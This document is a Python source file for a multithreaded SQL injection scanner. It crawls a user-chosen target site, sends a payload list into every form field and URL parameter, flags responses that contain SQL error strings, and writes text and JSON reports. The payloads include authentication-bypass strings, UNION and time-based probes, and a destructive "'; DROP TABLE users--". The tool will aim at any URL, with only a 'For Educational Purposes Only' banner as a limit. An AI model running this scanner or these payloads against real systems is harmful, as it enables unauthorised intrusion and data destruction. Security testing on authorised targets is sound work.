import requests
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
import time
import threading
from queue import Queue
import logging
from datetime import datetime

class SQLInjectionScanner:
    def __init__(self, target_url, threads=5, delay=1):
        """
        Initialize the SQL Injection Scanner
        
        Args:
            target_url: The URL to scan
            threads: Number of concurrent threads
            delay: Delay between requests in seconds
        """
        self.target_url = target_url
        self.threads = threads
        self.delay = delay
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # SQL Injection payloads for testing
        self.payloads = [
            "'",
            "' OR '1'='1",
            "' OR '1'='1'--",
            "' OR '1'='1'#",
            "admin'--",
            "1' AND '1'='1",
            "1' AND '1'='2",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "1' ORDER BY 1--",
            "1' ORDER BY 2--",
            "1' ORDER BY 3--",
            "'; DROP TABLE users--",
            "'; SELECT * FROM users--",
            "' WAITFOR DELAY '0:0:5'--",
            "1' AND SLEEP(5)--",
            "' OR sleep(5)='"
        ]
        
        # Error patterns that indicate SQL injection
        self.error_patterns = [
            "sql",
            "mysql",
            "sqlite",
            "postgresql",
            "oracle",
            "odbc",
            "driver",
            "db2",
            "microsoft ole db",
            "syntax error",
            "unclosed quotation mark",
            "you have an error in your sql",
            "warning: mysql",
            "mysql_fetch",
            "mysql_num_rows",
            "mysql_result",
            "pg_query",
            "sqlsrv_query",
            "odbc_exec",
            "db2_exec",
            "ora-",
            "plsql",
            "sqlite3",
            "sqlite_.*error",
            "query failed",
            "unknown column",
            "ambiguous column",
            "division by zero",
            "procedure or function"
        ]
        
        # Results storage
        self.vulnerabilities = []
        self.scanned_urls = set()
        self.url_queue = Queue()
        self.lock = threading.Lock()
        
        # Setup logging
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler('scan_log.txt'),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(__name__)
    
    def crawl(self, url):
        """
        Crawl the website to find all links and forms
        """
        try:
            if url in self.scanned_urls:
                return
            
            self.logger.info(f"Crawling: {url}")
            response = self.session.get(url, timeout=10)
            self.scanned_urls.add(url)
            
            # Parse HTML
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Find all links
            for link in soup.find_all('a', href=True):
                href = urljoin(url, link['href'])
                if urlparse(href).netloc == urlparse(self.target_url).netloc:
                    if href not in self.scanned_urls:
                        self.url_queue.put(href)
            
            # Find all forms
            forms = soup.find_all('form')
            for form in forms:
                form_action = form.get('action', '')
                form_url = urljoin(url, form_action)
                if urlparse(form_url).netloc == urlparse(self.target_url).netloc:
                    self.test_form(form, form_url)
            
            # Find all inputs in URL parameters
            if '?' in url:
                self.test_url_parameters(url)
            
            time.sleep(self.delay)
            
        except Exception as e:
            self.logger.error(f"Error crawling {url}: {str(e)}")
    
    def test_form(self, form, form_url):
        """
        Test a form for SQL injection vulnerabilities
        """
        try:
            inputs = form.find_all('input')
            data = {}
            
            # Prepare form data
            for input_tag in inputs:
                input_name = input_tag.get('name', '')
                input_type = input_tag.get('type', 'text')
                if input_name:
                    if input_type == 'text' or input_type == 'password':
                        data[input_name] = 'test'
                    elif input_type == 'hidden':
                        data[input_name] = input_tag.get('value', '')
            
            # Test each payload
            for payload in self.payloads:
                test_data = data.copy()
                for key in test_data:
                    test_data[key] = payload
                
                try:
                    method = form.get('method', 'get').lower()
                    if method == 'post':
                        response = self.session.post(form_url, data=test_data, timeout=10)
                    else:
                        response = self.session.get(form_url, params=test_data, timeout=10)
                    
                    # Check for SQL errors
                    response_text = response.text.lower()
                    for pattern in self.error_patterns:
                        if pattern.lower() in response_text:
                            vulnerability = {
                                'type': 'SQL Injection',
                                'url': form_url,
                                'method': method.upper(),
                                'parameter': key,
                                'payload': payload,
                                'evidence': f"Found pattern: {pattern}",
                                'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                            }
                            
                            with self.lock:
                                self.vulnerabilities.append(vulnerability)
                            
                            self.logger.warning(f"VULNERABLE: {form_url} - Parameter: {key}")
                            break
                    
                    time.sleep(self.delay)
                    
                except Exception as e:
                    self.logger.error(f"Error testing form {form_url}: {str(e)}")
                    
        except Exception as e:
            self.logger.error(f"Error parsing form: {str(e)}")
    
    def test_url_parameters(self, url):
        """
        Test URL parameters for SQL injection
        """
        try:
            parsed = urlparse(url)
            params = {}
            
            if parsed.query:
                for param in parsed.query.split('&'):
                    if '=' in param:
                        key, value = param.split('=', 1)
                        params[key] = value
            
            if not params:
                return
            
            base_url = url.split('?')[0]
            
            # Test each parameter
            for param_name, original_value in params.items():
                for payload in self.payloads:
                    test_params = params.copy()
                    test_params[param_name] = payload
                    
                    try:
                        response = self.session.get(base_url, params=test_params, timeout=10)
                        
                        # Check for SQL errors
                        response_text = response.text.lower()
                        for pattern in self.error_patterns:
                            if pattern.lower() in response_text:
                                vulnerability = {
                                    'type': 'SQL Injection',
                                    'url': base_url,
                                    'method': 'GET',
                                    'parameter': param_name,
                                    'payload': payload,
                                    'evidence': f"Found pattern: {pattern}",
                                    'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                                }
                                
                                with self.lock:
                                    self.vulnerabilities.append(vulnerability)
                                
                                self.logger.warning(f"VULNERABLE: {base_url} - Parameter: {param_name}")
                                break
                        
                        time.sleep(self.delay)
                        
                    except Exception as e:
                        self.logger.error(f"Error testing {base_url}: {str(e)}")
                        
        except Exception as e:
            self.logger.error(f"Error parsing URL parameters: {str(e)}")
    
    def worker(self):
        """
        Worker thread for crawling
        """
        while True:
            try:
                url = self.url_queue.get(timeout=5)
                self.crawl(url)
                self.url_queue.task_done()
            except:
                break
    
    def scan(self):
        """
        Start the scanning process
        """
        self.logger.info(f"Starting scan on {self.target_url}")
        self.logger.info(f"Using {self.threads} threads with {self.delay}s delay")
        
        # Start with target URL
        self.url_queue.put(self.target_url)
        
        # Start worker threads
        threads = []
        for _ in range(self.threads):
            t = threading.Thread(target=self.worker)
            t.start()
            threads.append(t)
        
        # Wait for all URLs to be processed
        self.url_queue.join()
        
        # Stop threads
        for t in threads:
            t.join(timeout=1)
        
        self.generate_report()
        return self.vulnerabilities
    
    def generate_report(self):
        """
        Generate a detailed report of findings
        """
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        report_file = f"sql_scan_report_{timestamp}.txt"
        
        with open(report_file, 'w') as f:
            f.write("=" * 80 + "\n")
            f.write("SQL INJECTION SCANNER REPORT\n")
            f.write(f"Target: {self.target_url}\n")
            f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Total URLs Scanned: {len(self.scanned_urls)}\n")
            f.write(f"Vulnerabilities Found: {len(self.vulnerabilities)}\n")
            f.write("=" * 80 + "\n\n")
            
            if self.vulnerabilities:
                for i, vuln in enumerate(self.vulnerabilities, 1):
                    f.write(f"Vulnerability #{i}\n")
                    f.write(f"Type: {vuln['type']}\n")
                    f.write(f"URL: {vuln['url']}\n")
                    f.write(f"Method: {vuln['method']}\n")
                    f.write(f"Parameter: {vuln['parameter']}\n")
                    f.write(f"Payload: {vuln['payload']}\n")
                    f.write(f"Evidence: {vuln['evidence']}\n")
                    f.write(f"Timestamp: {vuln['timestamp']}\n")
                    f.write("-" * 40 + "\n\n")
            else:
                f.write("No vulnerabilities found.\n")
            
            f.write("\n" + "=" * 80 + "\n")
            f.write("END OF REPORT\n")
            f.write("=" * 80 + "\n")
        
        self.logger.info(f"Report generated: {report_file}")
        
        # Also save as JSON
        import json
        json_file = f"sql_scan_report_{timestamp}.json"
        with open(json_file, 'w') as f:
            json.dump({
                'target': self.target_url,
                'scan_date': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
                'urls_scanned': len(self.scanned_urls),
                'vulnerabilities_found': len(self.vulnerabilities),
                'vulnerabilities': self.vulnerabilities,
                'scanned_urls': list(self.scanned_urls)
            }, f, indent=4)
        
        self.logger.info(f"JSON report saved: {json_file}")

def main():
    """
    Main function to run the scanner
    """
    print("=" * 60)
    print("SQL INJECTION SCANNER")
    print("For Educational Purposes Only")
    print("=" * 60)
    
    # Get target URL from user
    target = input("\nEnter target URL to scan (e.g., http://testphp.vulnweb.com): ").strip()
    
    if not target.startswith('http'):
        target = 'http://' + target
    
    # Get scan parameters
    try:
        threads = int(input("Enter number of threads (default 3): ") or "3")
        delay = float(input("Enter delay between requests in seconds (default 1): ") or "1")
    except:
        threads = 3
        delay = 1
    
    print(f"\nStarting scan on {target}...")
    print("This may take a few minutes...\n")
    
    # Create and run scanner
    scanner = SQLInjectionScanner(target, threads=threads, delay=delay)
    
    try:
        vulnerabilities = scanner.scan()
        
        print("\n" + "=" * 60)
        print("SCAN COMPLETED")
        print("=" * 60)
        print(f"Total URLs scanned: {len(scanner.scanned_urls)}")
        print(f"Vulnerabilities found: {len(vulnerabilities)}")
        
        if vulnerabilities:
            print("\nVulnerable endpoints:")
            for vuln in vulnerabilities:
                print(f"  - {vuln['url']} (Parameter: {vuln['parameter']})")
        
        print(f"\nReports saved: sql_scan_report_*.txt and sql_scan_report_*.json")
        
    except KeyboardInterrupt:
        print("\n\nScan interrupted by user")
    except Exception as e:
        print(f"\nError during scan: {str(e)}")

if __name__ == "__main__":
    main()